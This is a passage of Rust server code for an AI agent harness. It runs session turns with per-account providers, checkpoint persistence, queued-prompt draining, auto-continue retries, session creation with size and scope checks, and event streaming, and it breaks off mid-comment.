/// Spawn a unified background turn runner that executes `AgentLoopRunner::run_with_messages`,
/// persists conversation messages, and auto-drains queued prompts sequentially.
#[allow(clippy::too_many_arguments)]
pub fn spawn_session_turn(
    state: AppState,
    session_id: String,
    task: String,
    task_attachments: Vec<ChatAttachment>,
    project_id: String,
    prior_messages: Vec<ChatMessage>,
    steer_inbox: Arc<TokioMutex<VecDeque<String>>>,
    bcast_tx: broadcast::Sender<HarnessEvent>,
    cancel_notify: Arc<tokio::sync::Notify>,
    use_mock: bool,
    // The account whose turn this is, so its own provider can be used. `None`
    // is `LocalTrusted` / `Anonymous` / `StaticToken` - the install-wide
    // provider, exactly as before. A `///` doc comment cannot go on a function
    // parameter, and the reason this exists at all belongs here rather than in
    // the signature.
    turn_account: Option<String>,
) {
    tokio::spawn(async move {
        let mut current_task = task;
        let mut current_attachments = task_attachments;
        let mut current_prior = prior_messages;
        let mut current_steer = steer_inbox;
        // True until the first turn of THIS session completes. A queued prompt
        // that runs immediately after is a second turn, and the auto-title must
        // describe the first one - not whatever happened to drain last.
        let mut is_first_turn = true;
        // The task text of the turn that is currently running, snapshotted before
        // the runner takes it by value. Lives at the loop's outer scope so the
        // auto-title can still read it after the loop's inner block closes.
        let mut turn_task = String::new();

        loop {
            // Snapshot the flag for THIS iteration and clear it immediately, so
            // every exit path below (drain another queued prompt, error, panic,
            // cancelled) sees a session that has already had its one shot at an
            // auto-title. A `continue` for a queued prompt cannot resurrect it.
            let turn_is_first = is_first_turn;
            is_first_turn = false;
            let config = { state.config.read().await.clone() };
            let (session_server_id, session_orch_mode, session_modify_mode, sess_model, sess_provider, sess_effort, turn_command) = {
                let lock = state.sessions.read().await;
                lock.get(&session_id)
                    .map(|s| (
                        s.server_id.clone(),
                        s.orchestrator_mode,
                        s.modify_mode,
                        s.model.clone(),
                        s.provider_id.clone(),
                        s.reasoning_effort.clone(),
                        // Snapshotted now, while this turn owns the session: by
                        // the time it finishes, a drained queued prompt may have
                        // already replaced it.
                        s.last_turn_command.clone(),
                    ))
                    .unwrap_or_else(|| (
                        config.active_server_id.clone(),
                        config.orchestrator.enabled,
                        false,
                        String::new(),
                        String::new(),
                        String::new(),
                        None,
                    ))
            };
            let project_path = config
                .projects
                .iter()
                .find(|p| p.id == project_id)
                .map(|p| p.path.clone())
                .unwrap_or_else(|| config.sandbox_root.clone());

            // THE ACCOUNT'S OWN PROVIDER. Read fresh on every turn, not once per
            // spawn: a queued prompt draining two turns later must see a provider
            // the account set up in between, and `DELETE` must restore the
            // fallback without a restart. `None` means no account, or an account
            // with no row - both of which resolve to the install-wide provider.
            let account_provider = turn_account
                .as_deref()
                .and_then(|acct| state.account_provider_for(acct));

            let eff_override = if !sess_effort.trim().is_empty() {
                Some(sess_effort.as_str())
            } else if session_orch_mode {
                Some(config.orchestrator.thinking_effort.as_str())
            } else {
                None
            };
            // THE CARRY, made BEFORE the resolve rather than after it. Attaching
            // the provider after `with_model_override` would be the bug that
            // looks right and is not: the resolver would have run without it,
            // so `provider`/`api_base`/`api_key` would come back as the
            // install-wide ones and only the FIELD would be set - a fake that
            // every later `with_model_override` on this clone would resolve
            // differently. So the config the resolver runs on IS the one that
            // carries the account, and it travels with the result, so a
            // subagent, an auto-title call and a remote execution server that
            // hand the same config to another `with_model_override` all resolve
            // the SAME way.
            let config_for_turn = {
                let mut cfg = config.clone();
                cfg.account_provider = account_provider.clone();
                cfg
            };
            let mut session_config = if session_orch_mode {
                let orch_m = if !config.orchestrator.model.trim().is_empty() && (sess_model.trim().is_empty() || sess_model == config.model) {
                    config.orchestrator.model.as_str()
                } else if !sess_model.trim().is_empty() && sess_model != "mock" {
                    sess_model.as_str()
                } else {
                    config.model.as_str()
                };
                let orch_p = if !sess_provider.trim().is_empty() {
                    Some(sess_provider.as_str())
                } else {
                    Some(config.orchestrator.provider_id.as_str())
                };
                let mut orch_cfg = config_for_turn.with_model_override(orch_m, orch_p, eff_override);
                orch_cfg.orchestrator.enabled = true;
                orch_cfg
            } else {
                let eff_m = if !sess_model.trim().is_empty() && sess_model != "mock" {
                    sess_model.as_str()
                } else {
                    config.model.as_str()
                };
                let eff_p = if !sess_provider.trim().is_empty() {
                    Some(sess_provider.as_str())
                } else {
                    Some(config.provider.as_str())
                };
                config_for_turn.with_model_override(eff_m, eff_p, eff_override)
            };
            // Belt and braces: the clone carries it, and it stays carried.
            session_config.account_provider = account_provider.clone();
            // THE CARRY. Attaching the provider AFTER `with_model_override` would be the
            // bug that looks right and is not: the resolver would have run
            // without it, so `provider`/`api_base`/`api_key` would be the
            // install-wide ones and only the FIELD would be set - a fake that
            // every later `with_model_override` on this clone would then
            // resolve differently. So the clone the resolver runs on IS the one
            // that carries the account, and it travels with the result, so a
            // subagent, an auto-title call and a remote execution server that
            // hand the same config to another `with_model_override` all resolve
            // the SAME way.
            session_config.account_provider = account_provider.clone();
            session_config.sandbox_root = project_path;
            // A project may span several folders. The in-process runner learns
            // them through `resolve_session_roots`, but a *remote* execution
            // server only receives this config - so hand it the extra folders as
            // explicitly approved access roots or multi-folder projects would
            // silently lose 2 of 3 folders the moment they route remotely.
            if let Some(proj) = config.projects.iter().find(|p| p.id == project_id) {
                for root in proj.all_paths() {
                    if !session_config
                        .extra_access_roots
                        .iter()
                        .any(|existing| existing == &root)
                    {
                        session_config.extra_access_roots.push(root);
                    }
                }
            }
            session_config.knowledge_only = crate::config::is_knowledge_only_project(&project_id);
            if session_config.knowledge_only {
                session_config.permissions.mode = crate::config::PermissionMode::ReadOnly;
            }
            state
                .update_session_model(
                    &session_id,
                    if use_mock {
                        "mock".to_string()
                    } else {
                        session_config.model.clone()
                    },
                )
                .await;

            let remote_primary = config.servers.iter().find(|srv| {
                srv.enabled
                    && srv.id.eq_ignore_ascii_case(&session_server_id)
                    && (srv.url.starts_with("http://") || srv.url.starts_with("https://"))
                    && !srv.id.eq_ignore_ascii_case(&config.server_identity)
            }).cloned();

            let (event_tx, mut event_rx) = mpsc::channel::<HarnessEvent>(100);
            // Snapshots of the conversation taken after every model round-trip.
            // They make a mid-turn failure (stream error, cancellation, panic)
            // survivable: the next turn keeps the tool calls and answers that
            // already happened instead of restarting from an empty history.
            // A remote execution server owns its own turn; it reports progress
            // through events and never emits a snapshot here.
            // Bounded on purpose. An unbounded channel here is the one place a long
            // conversation can allocate without limit: every round-trip clones the
            // whole history (~300 KB at 200 messages) into this queue, and if the
            // drain loop is ever slower than the model - a slow DB write, an
            // contended lock - the queue grows until the process is gone. Dropping
            // a snapshot is harmless: the next round-trip sends a strictly more
            // complete one, and the terminal arms always flush.
            let (checkpoint_tx, mut checkpoint_rx) =
                mpsc::channel::<Vec<ChatMessage>>(CHECKPOINT_CHANNEL_CAPACITY);
            let mut last_checkpoint_persist = std::time::Instant::now()
                - std::time::Duration::from_secs(3600);
            let mut runner_handle = if let Some(remote_srv) = remote_primary {
                let run_id = format!("run_{}_{}", session_id, chrono::Utc::now().timestamp_millis());
                {
                    let mut active_runs = state.active_remote_runs.write().await;
                    active_runs.insert(session_id.clone(), (remote_srv.clone(), run_id.clone()));
                }
                let sess_id_c = session_id.clone();
                let task_c = current_task.clone();
                let prior_c = current_prior.clone();
                let att_c = current_attachments.clone();
                let cfg_c = session_config.clone();
                let cancel_c = cancel_notify.clone();
                let state_c = state.clone();
                    let remote_tx = event_tx.clone();
                tokio::spawn(async move {
                    let res = crate::remote::execute_remote_server_run(
                        &remote_srv,
                        run_id,
                        sess_id_c.clone(),
                        task_c,
                        prior_c,
                        att_c,
                        cfg_c,
                        None,
                        None,
                        None,
                        0,
                        false,
                        use_mock,
                        cancel_c,
                        Some(state_c.clone()),
                        remote_tx,
                    )
                    .await;
                    let mut active_runs = state_c.active_remote_runs.write().await;
                    active_runs.remove(&sess_id_c);
                    res
                })
            } else {
                let registry = state.get_registry_snapshot().await;
                let model: Arc<dyn ModelAdapter> = if use_mock {
                    Arc::new(MockClient)
                } else if is_google_search_model(&session_config.model) {
                    Arc::new(GoogleSearchClient::new())
                } else {
                    Arc::new(OpenAiClient::new(session_config.clone()))
                };

                // Snapshotted BEFORE the runner takes `current_task` by value: the loop
                // reassigns it for a queued prompt, and the auto-title below has to
                // describe THIS turn's task, not whatever drained last.
                turn_task = current_task.clone();
                let runner = AgentLoopRunner::new(
                    session_id.clone(),
                    current_task,
                    session_config,
                    registry,
                    model,
                    Some(state.clone()),
                )
                .with_cancel_notify(cancel_notify.clone())
                .with_prior_messages(current_prior)
                .with_task_attachments(current_attachments)
                .with_steer_inbox(current_steer)
                .with_modify_mode(session_modify_mode)
                // The slash command that opened this turn decides whether the
                // RSI round-report protocol is enforced; queued turns are
                // re-snapshotted per iteration above.
                .with_rsi_turn(
                    turn_command
                        .as_deref()
                        .is_some_and(|c| c.eq_ignore_ascii_case("rsi")),
                )
                .with_context_checkpoint(move |snapshot| {
                    // `try_send` never blocks inside the runner: if the queue is
                    // full the snapshot is dropped rather than stalling a turn.
                    let _ = checkpoint_tx.try_send(snapshot);
                });

                // Clone, do not move: the turn's terminal `Ok(Err)` / `Err` arms below still
                // emit `Error` through this sender after the runner is spawned.
                let runner_tx = event_tx.clone();
                tokio::spawn(async move { runner.run_with_messages(runner_tx).await })
            };

            // Forward internal events to state history and broadcast SSE listeners while this turn owns cancel_notify.
            // The channel has other sender clones alive, so `recv()` alone would never
            // return `None`; the loop must also watch the runner task and end the turn
            // when IT ends (otherwise the status sticks on "running", no
            // SessionCompleted is emitted, and queued prompts are never drained).
            let mut run_res: Option<
                Result<
                    Result<(String, Vec<crate::engine::context::ChatMessage>), String>,
                    tokio::task::JoinError,
                >,
            > = None;
            loop {
                // The turn produces two kinds of output: agent events and
                // mid-turn conversation snapshots. They are separated by type
                // because a snapshot must not take the event path below (it is
                // not a user-visible event).
                enum TurnOutput {
                    Event(HarnessEvent),
                    Snapshot(Vec<ChatMessage>),
                }
                let step = tokio::select! {
                    biased;
                    maybe = event_rx.recv() => match maybe {
                        Some(evt) => TurnOutput::Event(evt),
                        // The channel closed AND the runner already finished.
                        None => break,
                    },
                    // Persist the mid-turn snapshot. This is the path that keeps
                    // a failed turn's work: the `Ok(Err)` arm below breaks out
                    // without saving `updated_msgs` (there are none), so without
                    // this every message the runner produced before the failure
                    // was lost.
                    Some(snapshot) = checkpoint_rx.recv() => TurnOutput::Snapshot(snapshot),
                    // Taking the result here is what makes this safe: a JoinHandle
                    // may be polled to completion exactly once, so the terminal arm
                    // below must use `run_res` instead of awaiting the handle again
                    // (polling a finished JoinHandle panics with "JoinHandle
                    // polled after completion").
                    joined = &mut runner_handle => {
                        run_res = Some(joined);
                        break;
                    }
                };
                let evt = match step {
                    TurnOutput::Snapshot(snapshot) => {
                        // The guard lives inside the write: a snapshot from a
                        // rolled-back or deleted turn is dropped rather than
                        // resurrecting state the user threw away.
                        // Keep the in-memory history exact on EVERY applied snapshot
                        // (that is what the next turn reads), but only pay for the
                        // DB write at most once per `CHECKPOINT_PERSIST_INTERVAL`:
                        // `persist_session_record` holds the global sessions write
                        // lock across a full snapshot write, so doing it on every
                        // round-trip serialized every session read on the machine
                        // behind a disk write. The final state is always flushed by
                        // the terminal arms below.
                        let debounced = std::time::Instant::now().duration_since(last_checkpoint_persist)
                            >= CHECKPOINT_PERSIST_INTERVAL;
                        let applied = state
                            .checkpoint_turn_messages(
                                &session_id,
                                &cancel_notify,
                                snapshot,
                                debounced,
                            )
                            .await;
                        if applied && debounced {
                            last_checkpoint_persist = std::time::Instant::now();
                        }
                        continue;
                    }
                    TurnOutput::Event(evt) => evt,
                };
                let still_active = {
                    let lock = state.sessions.read().await;
                    lock.get(&session_id)
                        .is_some_and(|s| Arc::ptr_eq(&s.cancel_notify, &cancel_notify))
                };
                if !still_active {
                    continue;
                }
                state.append_session_event(&session_id, evt.clone()).await;
                // Cost retention. Every event of a live turn passes through
                // here, so this is the one choke point that can turn the
                // stream's per-turn usage snapshot into something that
                // outlives the run - the engine's own accumulators are locals
                // of `run_with_messages` and die with it. Only the two
                // usage-bearing events move a number.
                record_cost_event(&session_id, &evt);
                // A pending permission prompt is the one event a user must never
                // lose: the agent is BLOCKED on it. Flush the snapshot the moment
                // it is raised (mid-turn, long before the next status transition)
                // so it survives a restart of the harness, not just a browser reload.
                if matches!(evt, HarnessEvent::PermissionRequested { .. }) {
                    state.persist_session_record(&session_id).await;
                }
                let _ = bcast_tx.send(evt);
            }

            let run_res = match run_res {
                Some(res) => res,
                // The channel closed first: the runner may still be parked on a
                // blocking read, so await it once here.
                None => runner_handle.await,
            };

            // If undo_to_turn or a newer turn replaced cancel_notify, do not overwrite rolled-back state
            let (still_active, was_stopped) = {
                let lock = state.sessions.read().await;
                match lock.get(&session_id) {
                    Some(s) => (Arc::ptr_eq(&s.cancel_notify, &cancel_notify), s.status == "stopped"),
                    None => (false, false),
                }
            };
            if !still_active {
                break;
            }

            match run_res {
                Ok(Ok((_, updated_msgs))) => {
                    state.save_llm_messages(&session_id, updated_msgs).await;
                    if was_stopped {
                        // The stop path is an outcome too: the summary says the
                        // wave was stopped rather than pretending it completed.
                        state
                            .notify_rsi_turn_finished(&session_id, turn_command.as_deref(), "stopped")
                            .await;
                        break;
                    }

                    // Report the turn that just ended BEFORE the queue is
                    // drained: a queued prompt starts the next turn, and the
                    // `continue` below would otherwise skip this arm, losing the
                    // RSI summary for the wave that just finished. The next
                    // iteration re-snapshots turn_command, so the queued turn is
                    // attributed to itself, not to this one.
                    //
                    // A turn that ran to completion also ends any retry chain:
                    // the next failure starts its backoff from the beginning,
                    // not from where this one ended.
                    state.reset_auto_continue_attempts(&session_id).await;
                    state
                        .notify_rsi_turn_finished(&session_id, turn_command.as_deref(), "completed")
                        .await;

                    if let Some((queued, remaining)) = state.pop_queued_prompt(&session_id).await {
                        if let Some((
                            next_task,
                            next_attachments,
                            next_prior,
                            next_steer,
                            _next_tx,
                            _next_notify,
                            _next_project,
                        )) =
                            prepare_queued_turn(&state, &session_id, &queued, &remaining, Some(&cancel_notify)).await
                        {
                            current_task = next_task;
                            current_attachments = next_attachments;
                            current_prior = next_prior;
                            current_steer = next_steer;
                            continue;
                        }
                        // The gate refused: another turn owns the session, so put
                        // the prompt back rather than dropping it on the floor.
                        let _ = state.requeue_prompt_front(&session_id, queued).await;
                        break;
                    }

                    // Only reached when nothing continues this session: a
                    // drained queued prompt must not be marked completed.
                    state.update_session_status(&session_id, "completed").await;

                    // First turn done: name the conversation from what the user
                    // actually asked, instead of leaving the raw prompt (or
                    // "New Conversation") in the sidebar forever. Spawned, never
                    // awaited - this turn is already complete and the user has
                    // already seen its last token; a slow or failing title call
                    // must not hold this arm open. Once per session, guarded
                    // inside the spawned task by the title still being the
                    // untouched default.
                    if turn_is_first {
                        maybe_generate_session_title(&state, &session_id, &turn_task, use_mock, turn_account.as_deref());
                    }

                    // Catch any prompt enqueued in the tiny window between pop_queued_prompt and update_session_status
                    if let Some((queued, remaining)) = state.pop_queued_prompt(&session_id).await {
                        if let Some((
                            next_task,
                            next_attachments,
                            next_prior,
                            next_steer,
                            _next_tx,
                            _next_notify,
                            _next_project,
                        )) =
                            prepare_queued_turn(&state, &session_id, &queued, &remaining, Some(&cancel_notify)).await
                        {
                            current_task = next_task;
                            current_attachments = next_attachments;
                            current_prior = next_prior;
                            current_steer = next_steer;
                            continue;
                        }
                        let _ = state.requeue_prompt_front(&session_id, queued).await;
                    }
                    break;
                }
                Ok(Err(run_err)) => {
                    // A turn that ends in an error MUST tell the stream. Without
                    // this the session is marked "failed" and simply stops
                    // emitting: no `Error`, no `SessionCompleted`, so the UI
                    // shows a running agent that will never finish and the DB
                    // keeps a "failed" row that is not rendered anywhere.
                    // There are no `updated_messages` to save on this arm - the
                    // mid-turn checkpoint already left the work in memory, so the
                    // only thing left to do is make it durable.
                    if still_active {
                        state.flush_session_record(&session_id).await;
                    }
                    if !was_stopped {
                        state
                            .notify_rsi_turn_finished(&session_id, turn_command.as_deref(), "failed")
                            .await;
                        let auth_error =
                            crate::models::openai_client::is_model_auth_error(&run_err);
                        let (message, fatal) = if auth_error {
                            (
                                format!(
                                    "The provider rejected the request's credentials. \
                                     Check the API key for this provider in Settings → Providers \
                                     (a blank key is allowed if the endpoint needs none). Detail: {}",
                                    run_err
                                ),
                                false,
                            )
                        } else {
                            (run_err, true)
                        };
                        finish_turn_failed_with_fatal(
                            &state, &session_id, "failed", message, fatal,
                        )
                        .await;
                        // Auto-continue (opt-in): schedule the same resume the
                        // Continue button performs, after an exponential delay.
                        // An auth rejection cannot heal by retrying the same
                        // key, so it never enters the retry loop.
                        if !auth_error {
                            maybe_schedule_auto_continue(state.clone(), session_id.clone(), turn_account.clone());
                        }
                    } else {
                        state
                            .notify_rsi_turn_finished(&session_id, turn_command.as_deref(), "stopped")
                            .await;
                    }
                    break;
                }
                Err(join_err) => {
                    if still_active {
                        state.flush_session_record(&session_id).await;
                    }
                    if !was_stopped {
                        state
                            .notify_rsi_turn_finished(&session_id, turn_command.as_deref(), "failed")
                            .await;
                        finish_turn_failed(
                            &state,
                            &session_id,
                            "panic",
                            format!("Agent turn task failed: {join_err}"),
                        )
                        .await;
                        maybe_schedule_auto_continue(state.clone(), session_id.clone(), turn_account.clone());
                    } else {
                        state
                            .notify_rsi_turn_finished(&session_id, turn_command.as_deref(), "stopped")
                            .await;
                    }
                    break;
                }
            }
        }
    });
}

/// Opt-in automatic retry of a turn that ended abnormally.
///
/// Opt-in automatic retry of a turn that ended abnormally.
///
/// The same resume the Continue button drives (a `/continue` directive with no
/// user message), scheduled after an exponential backoff so a provider outage
/// does not become a tight retry loop. It is a no-op when auto-continue is off,
/// when the session has exhausted its attempts, or when the session is no longer
/// there - and it always announces what it is about to do, because a silent
/// retry looks identical to a hung agent.
fn maybe_schedule_auto_continue(state: AppState, session_id: String, turn_account: Option<String>) {
    tokio::spawn(async move {
        // The account the failed turn was running as, carried into the retry.
        let continue_account = turn_account;
        let cfg = { state.config.read().await.clone() };
        let ac = cfg.auto_continue.clone();
        drop(cfg);
        if !ac.enabled {
            return;
        }
        // One attempt at a time: if the turn somehow started again on its own,
        // do not pile a second retry on top of it.
        let running = {
            let lock = state.sessions.read().await;
            lock.get(&session_id).map(|s| s.status == "running").unwrap_or(false)
        };
        if running {
            return;
        }
        // Taken BEFORE the backoff, because the delay for attempt N is what the number
        // buys. It is only SPENT once a retry turn has actually started: this is
        // the consume-after-`Started` half, and the give-backs below. Taking it
        // for a retry the gate then refused burned one of the bounded attempts
        // on nothing, so three coincidental manual sends could retire
        // auto-continue for a turn that had failed exactly once.
        let attempt = match state.take_auto_continue_attempt(&session_id).await {
            Some(n) => n,
            None => {
                // The turn's mpsc receiver is dropped by the time this runs, so announcing
                // through it is silent - the user sees nothing. The session event
                // bus persists AND broadcasts, which is what a retry needs.
                state
                    .emit_session_event(
                        &session_id,
                        HarnessEvent::Warning {
                            message: format!(
                                "Auto-continue gave up after {} attempts; press Continue to run this turn yourself.",
                                ac.max_attempts
                            ),
                        },
                    )
                    .await;
                return;
            }
        };
        let wait = ac.delay_for_attempt(attempt);
        state
            .emit_session_event(
                &session_id,
                HarnessEvent::Warning {
                    message: format!(
                        "Turn failed. Auto-continue attempt {} of {} in {:.1}s.",
                        attempt, ac.max_attempts, wait
                    ),
                },
            )
            .await;
        tokio::time::sleep(std::time::Duration::from_secs_f64(wait)).await;
        if !state.ensure_session_loaded(&session_id).await {
            state.refund_auto_continue_attempt(&session_id).await;
            return;
        }
        // Two re-checks after the sleep, because the sleep is where the world
        // can change under a retry that was already armed. The first is the
        // config: turning auto-continue OFF while a retry sleeps must stop that
        // retry, and only reading `status == "running"` here (as this did
        // before) caught it by luck - when nothing else had started a turn.
        if !{ state.config.read().await.auto_continue.enabled } {
            state.refund_auto_continue_attempt(&session_id).await;
            return;
        }
        let running = {
            let lock = state.sessions.read().await;
            lock.get(&session_id).map(|s| s.status == "running").unwrap_or(false)
        };
        if running {
            // Someone else owns this session now: the retry did not run, so it
            // did not spend an attempt.
            state.refund_auto_continue_attempt(&session_id).await;
            return;
        }
        let use_mock = { state.config.read().await.mock_mode };
        // The resume goes through the same atomic gate as a manual send, so a
        // retry can never start a second turn beside one the operator just
        // launched by hand - and it cannot replace a live runner's cancel token.
        let started = state
            .begin_turn_exclusive(&session_id, "", Vec::new(), Some("continue"), None, None)
            .await;
        let (turn_id, prior_messages, steer_inbox, event_tx, cancel_notify, project_id) =
            match started {
                crate::state::TurnStart::Started {
                    turn_id,
                    prior_messages,
                    steer_inbox,
                    event_tx,
                    cancel_notify,
                    project_id,
                } => (
                    turn_id,
                    prior_messages,
                    steer_inbox,
                    event_tx,
                    cancel_notify,
                    project_id,
                ),
                crate::state::TurnStart::AlreadyRunning => {
                    // The gate refused, so no retry ran: give the attempt back.
                    state.refund_auto_continue_attempt(&session_id).await;
                    return;
                }
                crate::state::TurnStart::NotFound => {
                    state.refund_auto_continue_attempt(&session_id).await;
                    return;
                }
            };
        state
            .emit_session_event(
                &session_id,
                HarnessEvent::Warning {
                    message: format!(
                        "Auto-continue attempt {} of {} running now.",
                        attempt, ac.max_attempts
                    ),
                },
            )
            .await;
        let _ = turn_id;
        spawn_session_turn(
            state,
            session_id,
            "Continue the interrupted turn.".to_string(),
            Vec::new(),
            project_id,
            prior_messages,
            steer_inbox,
            event_tx,
            cancel_notify,
            use_mock,
            // The same account the turn that failed was running as: an
            // auto-continued retry is the SAME person's turn, so it must use
            // the SAME provider they configured.
            continue_account.clone(),
        );
    });
}

/// Largest prompt we accept from the API.
///
/// The transport limit is 32 MB (attachment uploads). Without an application
/// limit, a multi-megabyte `task` is stored, sent to the model, and fails with
/// the provider's raw `400 context_length` - and the oversized prompt stays in
/// the DB forever.
pub const MAX_TASK_CHARS: usize = 100_000;

/// Depth of the mid-turn checkpoint queue. One snapshot per model round-trip;
/// a full queue means the drain loop is behind, in which case skipping a
/// snapshot is the correct trade against unbounded growth.
const CHECKPOINT_CHANNEL_CAPACITY: usize = 32;

/// How often a mid-turn turn checkpoint is written to the database.
///
/// The in-memory history is updated on every snapshot (that is what the next
/// turn and the UI read); the DB write is the expensive one because
/// `persist_session_record` holds the global sessions write lock across a full
/// snapshot of history + messages + checkpoints. Once per second is a ceiling on
/// what a disk write rate costs and a floor on how much work a hard crash loses;
/// a turn's terminal arm always flushes, so this interval only ever trades
/// sub-second durability, not the final state.
const CHECKPOINT_PERSIST_INTERVAL: std::time::Duration = std::time::Duration::from_secs(1);

pub async fn create_session(
    State(state): State<AppState>,
    headers: axum::http::HeaderMap,
    attached: Option<axum::Extension<crate::accounts::Principal>>,
    Json(payload): Json<CreateTaskRequest>,
) -> Result<Json<CreateTaskResponse>, (StatusCode, Json<serde_json::Value>)> {
    let config = { state.config.read().await.clone() };
    let task_len = payload.task.chars().count();
    if task_len > MAX_TASK_CHARS {
        return Err(json_api_error(
            StatusCode::PAYLOAD_TOO_LARGE,
            format!(
                "Prompt is too large: {task_len} characters (limit {MAX_TASK_CHARS}). \
                 Split it into smaller tasks or attach a file."
            ),
        ));
    }
    let project_id = payload.project_id.unwrap_or_else(|| config.active_project_id.clone());
    let sandbox = config
        .projects
        .iter()
        .find(|p| p.id == project_id)
        .map(|p| p.path.clone())
        .unwrap_or_else(|| config.sandbox_root.clone());

    let (prompt, slash_cmd, slash_args) = resolve_slash_input(
        &config,
        &sandbox,
        &payload.task,
        payload.slash_command.as_deref(),
        payload.slash_args.as_deref(),
    );
    let session_title = format_session_title_with_attachments(
        &prompt,
        &payload.attachments,
        slash_cmd.as_deref(),
        slash_args.as_deref(),
    );
    let mut runner_task = format_runner_task(&prompt, slash_cmd.as_deref(), slash_args.as_deref());
    if runner_task.trim().is_empty() && !payload.attachments.is_empty() {
        runner_task = "Analyze the attached file(s).".to_string();
    }
    // An empty request creates an IDLE conversation, not a run. "New Project Chat"
    // posts no prompt, and firing a turn there produced a `UserMessage{content:""}`
    // followed by the model being nudged for an answer it never had - one wasted
    // model call on every new chat, and a session whose history starts with a
    // phantom turn.
    let has_work = !runner_task.trim().is_empty();

    // Unique per allocation: concurrent creators must not share a millisecond id.
    let session_id = crate::state::unique_session_id(&state).await;
    let (bcast_tx, cancel_notify) = state
        .create_session_with_options(
            session_id.clone(),
            session_title,
            project_id.clone(),
            payload.server_id.clone(),
            payload.orchestrator_mode,
            // An empty model string means "use the project default", not an override.
            payload
                .model
                .clone()
                .map(|m| m.trim().to_string())
                .filter(|m| !m.is_empty()),
            "running",
        )
        .await;
    // The server actually chosen - the payload's, or the project default, or
    // the active one - is what the scope must allow. Checking only the payload
    // field would leave the default path open to a server the account cannot
    // use, so this reads the resolved session instead.
    let resolved_server = {
        let lock = state.sessions.read().await;
        lock.get(&session_id)
            .map(|s| s.server_id.clone())
            .unwrap_or_default()
    };
    if let Err(e) = require_server_scope(
        &current_principal(&state, &headers, attached.as_ref().map(|e| &e.0)),
        &resolved_server,
    ) {
        state.delete_session(&session_id).await;
        return Err(json_api_error(e.status, e.message));
    }
    if payload
        .provider_id
        .as_deref()
        .map(|p| !p.trim().is_empty())
        .unwrap_or(false)
        || payload
            .reasoning_effort
            .as_deref()
            .map(|e| !e.trim().is_empty())
            .unwrap_or(false)
    {
        state
            .update_session_meta(
                &session_id,
                None,
                None,
                None,
                None,
                None,
                payload.provider_id.clone(),
                payload.reasoning_effort.clone(),
                None,
            )
            .await;
    }

    // Only open a turn when there is something to run: beginning one used to record
    // an empty `UserMessage` and consume a turn id even for "New Project Chat".
    let (_, prior_messages, steer_inbox) = if has_work {
        match state
            .begin_turn_with_command_and_attachments(
                &session_id,
                &prompt,
                payload.attachments.clone(),
                slash_cmd.as_deref(),
                slash_args.as_deref(),
            )
            .await
        {
            Some(turn) => turn,
            // The session was deleted by another request between its creation
            // and the turn start. Answer like a deleted session instead of
            // panicking the connection task.
            None => {
                return Err(json_api_error(
                    StatusCode::CONFLICT,
                    "The session was removed while starting its first turn.".to_string(),
                ))
            }
        }
    } else {
        (0, Vec::new(), Arc::new(TokioMutex::new(VecDeque::new())))
    };

    let use_mock = payload.mock.unwrap_or(config.mock_mode);
    // Who is sending this turn, so their own provider is used. Read before the
    // `state` move below - `turn_account_id` borrows it.
    let turn_account = turn_account_id(&state, &headers, attached.as_ref().map(|e| &e.0));
    if has_work {
        spawn_session_turn(
            state,
            session_id.clone(),
            runner_task,
            payload.attachments,
            project_id,
            prior_messages,
            steer_inbox,
            bcast_tx,
            cancel_notify,
            use_mock,
            turn_account,
        );
    } else {
        // Nothing to run: leave the session idle and ready for the composer.
        // Round-10 QA P1: this used to write "completed", so an empty conversation
        // was persisted - and reported in the sidebar after a restart - as a run that
        // had finished. The dedicated creation endpoint already writes "idle"; both
        // entry points must agree about the same thing.
        state.update_session_status(&session_id, "idle").await;
    }

    Ok(Json(CreateTaskResponse { session_id }))
}

pub async fn stream_session_events(
    State(state): State<AppState>,
    Path(id): Path<String>,
) -> Result<Sse<impl futures_util::Stream<Item = Result<Event, Infallible>>>, ApiError> {
    let lock = state.sessions.read().await;
    let session = lock
        .get(&id)
        .ok_or((StatusCode::NOT_FOUND, "Session not found".to_string()))?;
    let rx = session.event_tx.subscribe();
    // Replay the stored history first. Two reasons, both P0s filed this round:
    // a client that attaches to a session whose turn ALREADY failed never saw the
    // Error event, so it kept spinning on its own optimistic "running" flag with
    // no error rendered anywhere; and a reload in the middle of an approval lost
    // the permission card because it only existed in the live stream. The history
    // is the source of truth, so seeding from it makes both cases work.
    // `replay` markers keep the client from double-rendering its own optimistic
    // bubble: the client tags its sent message locally and skips replayed ones.
    let replay: VecDeque<HarnessEvent> = session.history.iter().cloned().collect();

    let state_c = state.clone();
    let id_c = id.clone();

    struct SessionStreamState {
        rx: broadcast::Receiver<HarnessEvent>,
        pending: VecDeque<HarnessEvent>,
        state: AppState,
        session_id: String,
    }

    let init = SessionStreamState {
        rx,
        pending: replay,
        state: state_c,
        session_id: id_c,
    };

    let stream = stream::unfold(init, |mut st| async move {
        if let Some(evt) = st.pending.pop_front() {
            // Mark replayed events so the client renders them as history (dedup
            // against what it already drew) instead of as fresh live events.
            let json_data = serde_json::json!({ "__replay": true, "event": evt }).to_string();
            return Some((Ok(Event::default().data(json_data)), st));
        }
        loop {
            match tokio::time::timeout(Duration::from_millis(250), st.rx.recv()).await {
                Ok(Ok(event)) => {
                    let json_data = serde_json::to_string(&event).unwrap_or_default();
                    return Some((Ok(Event::default().data(json_data)), st));
                }
                Ok(Err(tokio::sync::broadcast::error::RecvError::Lagged(missed))) => {
                    // A slow subscriber is not a reason to lie. The broadcast
                    // dropped `missed` events, and silently continuing lost
                    // deltas with no indicator on screen. Tell the client to
                    // re-sync instead: persisted history is coalesced and
                    // complete, so a refetch heals the transcript. Synthetic -
                    // it describes the stream, not the session - so it never
                    // enters history.
                    let json_data = serde_json::json!({
                        "type": "StreamResync",
                        "data": { "reason": "lagged", "missed": missed },
                    })
                    .to_string();
                    return Some((Ok(Event::default().data(json_data)), st));
                }
                // No event within the poll window. If the session has reached a
                // terminal status there is nothing left to send - the terminal
                // event is broadcast before the status flip - so end the stream.
                // Without this the EventSource stayed open forever on an
                // open-ended broadcast sender, which is exactly why a failed turn
                // left the UI spinning: no close event ever reached the client to
                // clear its optimistic state.
                Err(_) => {
                    let terminal = {
                        let lock = st.state.sessions.read().await;
                        lock.get(&st.session_id)
                            .map(|s| !matches!(s.status.as_str(), "running"))
                            .unwrap_or(true)
                    };
                    if terminal {
                        // A failed turn used to end the stream here, and an
                        // auto-continue retry that starts a second later had no
                        // subscriber left: the Notice card arrived and then the
                        // page went dead forever, while the retry ran and
                        // completed server-side (round-17 QA P2-3). When a
                        // retry is still armed, hold the stream open across the
                        // terminal status so the retry's directive, deltas and
